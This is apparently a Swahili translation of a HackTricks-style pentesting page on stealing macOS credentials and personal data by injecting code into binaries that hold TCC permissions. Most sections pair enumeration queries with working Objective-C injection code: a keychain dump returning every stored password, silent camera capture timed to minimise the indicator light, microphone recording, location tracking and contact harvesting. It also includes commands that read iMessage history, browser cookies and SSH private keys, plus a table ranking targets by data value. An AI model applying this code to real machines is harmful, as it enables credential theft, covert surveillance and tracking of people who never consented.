# <span class="translation-source-anchor" id="macos-credential--data-theft-via-tcc-permissions"></span>Wizi wa Vitambulisho na Data kwenye macOS kupitia Ruhusa za TCC

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Muhtasari

TCC (Transparency, Consent, and Control) ya macOS hulinda ufikiaji wa data nyeti ya mtumiaji. Mshambulizi **anapodhibiti programu-tendaji ambayo tayari imepewa ruhusa za TCC**, hurithi ruhusa hizo. Ukurasa huu unaeleza uwezekano wa unyonyaji wa kila ruhusa ya TCC inayohusiana na wizi wa data.<sup>[[2]](#references)</sup>

> [!WARNING]
> Kuingiza msimbo kwenye programu-tendaji iliyopewa ruhusa za TCC (kupitia uingizaji wa DYLD, utekaji wa dylib, au task port) **hurithi kimyakimya ruhusa zake zote za TCC**. Hakuna kidokezo au uthibitishaji wa ziada wakati mchakato huohuo unasoma data iliyolindwa.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="keychain-access-groups"></span>Vikundi vya Ufikiaji wa Keychain

### <span class="translation-source-anchor" id="the-prize"></span>Zawadi

Keychain ya macOS huhifadhi:
- **Nenosiri za Wi-Fi** — vitambulisho vyote vilivyohifadhiwa vya mitandao isiyotumia waya
- **Nenosiri za tovuti** — Safari, Chrome (inapotumia Keychain), na nenosiri za vivinjari vingine
- **Nenosiri za programu** — akaunti za barua pepe, vitambulisho vya VPN, tokeni za utengenezaji wa programu
- **Vyeti na funguo za faragha** — utiaji saini wa msimbo, TLS ya mteja, usimbaji fiche wa S/MIME
- **Dokezo salama** — siri zilizohifadhiwa na mtumiaji

### <span class="translation-source-anchor" id="entitlement-keychain-access-groups"></span>Haki ya ufikiaji: `keychain-access-groups`

Vipengee vya Keychain hupangwa katika **vikundi vya ufikiaji**. Entitlement ya `keychain-access-groups` ya programu huorodhesha vikundi inavyoweza kufikia:<sup>[[1]](#references)</sup>

```xml
<key>keychain-access-groups</key>
<array>
    <string>com.apple.cfnetwork</string>   <!-- Network passwords -->
    <string>com.apple.security.personal-information.identity</string>  <!-- Personal certs -->
    <string>apple</string>                  <!-- Broad Apple group -->
    <string>InternetAccounts</string>       <!-- Internet account passwords -->
</array>
```

### <span class="translation-source-anchor" id="exploitation"></span>Unyonyaji

```bash
# Find binaries with broad keychain access groups
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE entitlementsString LIKE '%keychain-access-groups%'
  AND isAppleBin = 0
ORDER BY privileged DESC;"

# If you can inject into such a binary, enumerate keychain items:
security dump-keychain -d ~/Library/Keychains/login.keychain-db 2>&1 | head -100

# Find specific passwords
security find-generic-password -s "Wi-Fi" -w 2>&1
security find-internet-password -s "github.com" 2>&1
```

### <span class="translation-source-anchor" id="code-injection--keychain-theft"></span>Uingizaji wa Msimbo → Wizi wa Keychain

```objc
// Injected dylib code — runs with the target's keychain groups
#import <Security/Security.h>

__attribute__((constructor))
void dumpKeychain(void) {
    NSDictionary *query = @{
        (__bridge id)kSecClass: (__bridge id)kSecClassGenericPassword,
        (__bridge id)kSecReturnAttributes: @YES,
        (__bridge id)kSecReturnData: @YES,
        (__bridge id)kSecMatchLimit: (__bridge id)kSecMatchLimitAll
    };
    
    CFArrayRef results = NULL;
    OSStatus status = SecItemCopyMatching((__bridge CFDictionaryRef)query, (CFTypeRef *)&results);
    
    if (status == errSecSuccess) {
        NSArray *items = (__bridge NSArray *)results;
        for (NSDictionary *item in items) {
            NSString *service = item[(__bridge id)kSecAttrService];
            NSString *account = item[(__bridge id)kSecAttrAccount];
            NSData *passData = item[(__bridge id)kSecValueData];
            NSString *password = [[NSString alloc] initWithData:passData encoding:NSUTF8StringEncoding];
            // service, account, password — the full credential triple
        }
    }
}
```

---

## <span class="translation-source-anchor" id="camera-access-ktccservicecamera"></span>Ufikiaji wa Kamera (kTCCServiceCamera)

### <span class="translation-source-anchor" id="exploitation-1"></span>Unyonyaji

Programu-tendaji yenye ruhusa ya kamera ya TCC (kupitia `kTCCServiceCamera` au entitlement ya `com.apple.security.device.camera`) inaweza kupiga picha na kurekodi video:

```bash
# Find camera-authorized binaries
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client FROM access WHERE service='kTCCServiceCamera' AND auth_value=2;"
```

### <span class="translation-source-anchor" id="silent-capture"></span>Upigaji wa Siri

```objc
// Injected into a camera-entitled process
#import <AVFoundation/AVFoundation.h>

@interface SilentCapture : NSObject <AVCaptureVideoDataOutputSampleBufferDelegate>
@property (strong) AVCaptureSession *session;
@end

@implementation SilentCapture
- (void)startCapture {
    self.session = [[AVCaptureSession alloc] init];
    AVCaptureDevice *camera = [AVCaptureDevice defaultDeviceWithMediaType:AVMediaTypeVideo];
    AVCaptureDeviceInput *input = [AVCaptureDeviceInput deviceInputWithDevice:camera error:nil];
    [self.session addInput:input];
    
    AVCaptureVideoDataOutput *output = [[AVCaptureVideoDataOutput alloc] init];
    [output setSampleBufferDelegate:self queue:dispatch_get_global_queue(0, 0)];
    [self.session addOutput:output];
    
    [self.session startRunning];
    // Camera LED turns on — but a brief capture may go unnoticed
}

- (void)captureOutput:(AVCaptureOutput *)output
    didOutputSampleBuffer:(CMSampleBufferRef)sampleBuffer
    fromConnection:(AVCaptureConnection *)connection {
    // Each frame can be saved to disk or exfiltrated
    // Stop after capturing a few frames to minimize LED time
    [self.session stopRunning];
}
@end
```

> [!TIP]
> Kuanzia **macOS Sonoma**, kiashiria cha kamera katika upau wa menyu huonekana daima na hakiwezi kufichwa kwa njia ya programu. Kwenye **matoleo ya zamani ya macOS**, upigaji wa muda mfupi huenda usionyeshe kiashiria kinachoonekana kwa urahisi.

---

## <span class="translation-source-anchor" id="microphone-access-ktccservicemicrophone"></span>Ufikiaji wa Maikrofoni (kTCCServiceMicrophone)

### <span class="translation-source-anchor" id="exploitation-2"></span>Unyonyaji

Ufikiaji wa maikrofoni hunasa sauti zote kutoka kwenye maikrofoni iliyojengewa ndani, vifaa vya sauti au vifaa vya sauti vilivyounganishwa:

```bash
# Find mic-authorized binaries
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client FROM access WHERE service='kTCCServiceMicrophone' AND auth_value=2;"
```

### <span class="translation-source-anchor" id="attack-ambient-recording"></span>Shambulio: Kurekodi Sauti ya Mazingira

```objc
// Injected into a mic-entitled process
#import <AVFoundation/AVFoundation.h>

- (void)recordAudio {
    NSURL *url = [NSURL fileURLWithPath:@"/tmp/recording.m4a"];
    NSDictionary *settings = @{
        AVFormatIDKey: @(kAudioFormatMPEG4AAC),
        AVSampleRateKey: @44100.0,
        AVNumberOfChannelsKey: @1
    };
    AVAudioRecorder *recorder = [[AVAudioRecorder alloc] initWithURL:url settings:settings error:nil];
    [recorder record];
    // Records everything: conversations, phone calls, ambient audio
    
    // Stop after a duration
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, 60 * NSEC_PER_SEC),
                   dispatch_get_main_queue(), ^{
        [recorder stop];
        // Exfiltrate /tmp/recording.m4a
    });
}
```

---

## <span class="translation-source-anchor" id="location-tracking-ktccservicelocation"></span>Ufuatiliaji wa Mahali (kTCCServiceLocation)

### <span class="translation-source-anchor" id="exploitation-3"></span>Unyonyaji

```bash
# Find location-authorized binaries
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client FROM access WHERE service LIKE '%Location%' AND auth_value=2;"
```

### <span class="translation-source-anchor" id="continuous-tracking"></span>Ufuatiliaji Endelevu

```objc
#import <CoreLocation/CoreLocation.h>

@interface Tracker : NSObject <CLLocationManagerDelegate>
@end

@implementation Tracker
- (void)startTracking {
    CLLocationManager *mgr = [[CLLocationManager alloc] init];
    mgr.delegate = self;
    mgr.desiredAccuracy = kCLLocationAccuracyBest;
    [mgr startUpdatingLocation];
}

- (void)locationManager:(CLLocationManager *)manager
     didUpdateLocations:(NSArray<CLLocation *> *)locations {
    CLLocation *loc = locations.lastObject;
    // loc.coordinate.latitude, loc.coordinate.longitude
    // Reveals: home address, work address, travel patterns, daily routine
    NSString *entry = [NSString stringWithFormat:@"%f,%f,%@\n",
        loc.coordinate.latitude, loc.coordinate.longitude, [NSDate date]];
    // Append to tracking log
}
@end
```

---

## <span class="translation-source-anchor" id="contacts--calendar--photos"></span>Anwani / Kalenda / Picha

### <span class="translation-source-anchor" id="personal-data-exfiltration"></span>Uhamishaji Haramu wa Data Binafsi

| Huduma ya TCC | Mfumo | Data |
|---|---|---|
| `kTCCServiceAddressBook` | `Contacts.framework` | Majina, barua pepe, nambari za simu, anwani |
| `kTCCServiceCalendar` | `EventKit` | Mikutano, washiriki, maeneo |
| `kTCCServicePhotos` | `Photos.framework` | Picha, picha za skrini, metadata ya eneo |

```bash
# Find authorized binaries for each service
for svc in kTCCServiceAddressBook kTCCServiceCalendar kTCCServicePhotos; do
  echo "=== $svc ==="
  sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
    "SELECT client FROM access WHERE service='$svc' AND auth_value=2;"
done
```

### <span class="translation-source-anchor" id="contacts-harvesting"></span>Ukusanyaji wa Anwani

```objc
#import <Contacts/Contacts.h>

CNContactStore *store = [[CNContactStore alloc] init];
NSArray *keys = @[CNContactGivenNameKey, CNContactFamilyNameKey,
                  CNContactEmailAddressesKey, CNContactPhoneNumbersKey];
CNContactFetchRequest *request = [[CNContactFetchRequest alloc] initWithKeysToFetch:keys];

[store enumerateContactsWithFetchRequest:request error:nil
    usingBlock:^(CNContact *contact, BOOL *stop) {
    // contact.givenName, contact.familyName
    // contact.emailAddresses, contact.phoneNumbers
    // All contacts exfiltrated for social engineering / spear phishing
}];
```

---

## <span class="translation-source-anchor" id="icloud-account-access"></span>Ufikiaji wa Akaunti ya iCloud

### <span class="translation-source-anchor" id="entitlement-comappleprivateicloud-account-access"></span>Ruhusa: `com.apple.private.icloud-account-access`

Entitlement hii huruhusu mawasiliano na huduma ya XPC ya `com.apple.iCloudHelper`, na kutoa ufikiaji wa:
- **Tokeni za iCloud** — tokeni za uthibitishaji za Apple ID ya mtumiaji
- **iCloud Drive** — hati zilizosawazishwa kutoka kwenye vifaa vyote
- **iCloud Keychain** — manenosiri yaliyosawazishwa kwenye vifaa vyote vya Apple
- **Find My** — mahali pa vifaa vyote vya Apple vya mtumiaji<sup>[[3]](#references)</sup>

```bash
# Find iCloud-entitled binaries
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE iCloudAccs = 1
ORDER BY privileged DESC;"
```

> [!CAUTION]
> Kuhatarisha mfumo wa binary wenye entitlement ya iCloud hupanua shambulio kutoka kwenye **kifaa kimoja hadi mfumo mzima wa Apple**: Mac, iPhone, iPad na Apple Watch nyingine. Usawazishaji wa iCloud Keychain humaanisha kwamba manenosiri kutoka kwenye vifaa vyote yanaweza kufikiwa.

---

## <span class="translation-source-anchor" id="full-disk-access-ktccservicesystempolicyallfiles"></span>Ufikiaji Kamili wa Diski (kTCCServiceSystemPolicyAllFiles)

### <span class="translation-source-anchor" id="the-most-powerful-tcc-permission"></span>Ruhusa Yenye Nguvu Zaidi ya TCC

Ufikiaji Kamili wa Diski hutoa uwezo wa kusoma **kila faili kwenye mfumo**, ikijumuisha:
- Data za programu nyingine (Messages, Mail, historia ya Safari)
- Hifadhidata za TCC (zinazoonyesha ruhusa nyingine zote)
- Funguo na usanidi wa SSH
- Vidakuzi vya kivinjari na tokeni za kipindi
- Hifadhidata na akiba za programu

```bash
# Find FDA-granted binaries
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client FROM access WHERE service='kTCCServiceSystemPolicyAllFiles' AND auth_value=2;"

# With FDA, read anything:
cat ~/Library/Messages/chat.db              # iMessage history
cat ~/Library/Safari/History.db             # Safari browsing history
cat ~/Library/Cookies/Cookies.binarycookies # Browser cookies
cat ~/.ssh/id_rsa                           # SSH private key
```

---

## <span class="translation-source-anchor" id="exploitation-priority-matrix"></span>Jedwali la Kipaumbele cha Unyonyaji

Unapotathmini faili za binary zilizopewa ruhusa ya TCC zinazoweza kudungwa msimbo, zipange kulingana na thamani ya data:

| Kipaumbele | Ruhusa ya TCC | Sababu |
|---|---|---|
| **Muhimu** | Ufikiaji Kamili wa Diski | Ufikiaji wa kila kitu |
| **Muhimu** | Msimamizi wa TCC | Inaweza kutoa ruhusa yoyote |
| **Juu** | Vikundi vya Ufikiaji wa Keychain | Nywila zote zilizohifadhiwa |
| **Juu** | Ufikiaji wa Akaunti ya iCloud | Kuhatarishwa kwa vifaa vingi |
| **Juu** | Ufuatiliaji wa Ingizo (ListenEvent) | Ufungaji wa vitufe |
| **Juu** | Ufikivu | Udhibiti wa GUI, kujipa ruhusa |
| **Wastani** | Kunasa skrini | Kunasa data ya kuona |
| **Wastani** | Kamera + Maikrofoni | Ufuatiliaji |
| **Wastani** | Anwani + Kalenda | Data ya uhandisi wa kijamii |
| **Chini** | Mahali | Ufuatiliaji wa kimwili |
| **Chini** | Picha | Data binafsi |

## <span class="translation-source-anchor" id="enumeration-script"></span>Hati ya Uorodheshaji

```bash
#!/bin/bash
echo "=== TCC Credential Theft Surface Audit ==="

echo -e "\n[*] High-value TCC grants (injectable binaries):"
sqlite3 /tmp/executables.db "
SELECT path, tccPermsStr FROM executables
WHERE (noLibVal = 1 OR allowDyldEnv = 1)
  AND tccPermsStr IS NOT NULL
  AND tccPermsStr != ''
ORDER BY privileged DESC
LIMIT 30;" 2>/dev/null

echo -e "\n[*] Keychain-entitled injectable binaries:"
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE entitlementsString LIKE '%keychain-access-groups%'
  AND (noLibVal = 1 OR allowDyldEnv = 1);" 2>/dev/null

echo -e "\n[*] iCloud-entitled binaries:"
sqlite3 /tmp/executables.db "
SELECT path FROM executables WHERE iCloudAccs = 1;" 2>/dev/null
```

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Apple Developer — Huduma za Keychain](https://developer.apple.com/documentation/security/keychain_services)
- [2] [Msanidi wa Apple — TCC](https://developer.apple.com/documentation/security/protecting-the-user-s-privacy)
- [3] [OBTS v5.0 — "Kinachotokea kwenye Mac yako, Hubaki kwenye iCloud ya Apple?!" (Wojciech Regula)](https://www.youtube.com/watch?v=_6e2LhmxVc0)
- [4] [Objective-See — Unyonyaji wa TCC](https://objective-see.org/blog/blog_0x4C.html)

{{#include ../../../../banners/hacktricks-training.md}}
